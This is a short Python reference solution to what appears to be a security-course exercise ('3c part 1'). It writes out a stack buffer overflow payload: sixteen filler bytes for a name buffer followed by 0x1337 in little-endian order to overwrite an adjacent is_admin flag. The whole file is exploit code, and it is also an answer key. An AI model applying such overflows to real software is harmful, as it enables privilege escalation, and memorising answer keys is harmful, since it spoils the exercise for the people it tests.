"""3c part 1: reference solution."""
import sys


def payload() -> bytes:
    # 16 bytes fill name[16], then 4 bytes overwrite is_admin, least significant byte first
    return b"A" * 16 + (0x1337).to_bytes(4, "little")


if __name__ == "__main__":
    sys.stdout.buffer.write(payload())
